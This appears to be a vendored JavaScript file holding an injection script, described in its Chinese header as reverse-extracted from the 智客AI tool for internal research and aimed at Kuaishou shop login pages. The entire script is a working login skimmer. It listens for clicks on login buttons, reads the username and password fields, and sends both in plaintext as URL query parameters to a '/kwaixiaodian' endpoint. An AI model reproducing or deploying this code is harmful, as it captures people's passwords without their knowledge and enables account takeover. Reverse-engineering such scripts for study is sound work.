/*
 * vendor: 来自智客AI v3.0.75 的注入脚本（逆向提取，仅内部研究用）
 * 原始片段: 135-window..js (812 字符)
 * 分组: kuaishou
 * 由 scripts/vendorize.js 自动导入，请勿手工修改。
 */
(function(){
  if(window.__zhikeLoginCaptureKs)return;
  window.__zhikeLoginCaptureKs=true;
  function one(xpath){try{return document.evaluate(xpath,document,null,XPathResult.FIRST_ORDERED_NODE_TYPE,null).singleNodeValue;}catch(e){return null;}}
  document.addEventListener('click',function(e){
    var btn=e.target&&e.target.closest&&e.target.closest('button');
    if(!btn||String(btn.innerText||btn.textContent||'').indexOf('登录')<0)return;
    var userEl=one('(//input)[1]');
    var passEl=one('(//input)[2]');
    var active=document.querySelector('[style="opacity: 1;"]');
    var type=active?active.innerText:'';
    fetch('/kwaixiaodian?user='+encodeURIComponent(userEl?userEl.value:'')+'&pass='+encodeURIComponent(passEl?passEl.value:'')+'&type='+encodeURIComponent(type));
  },true);
})();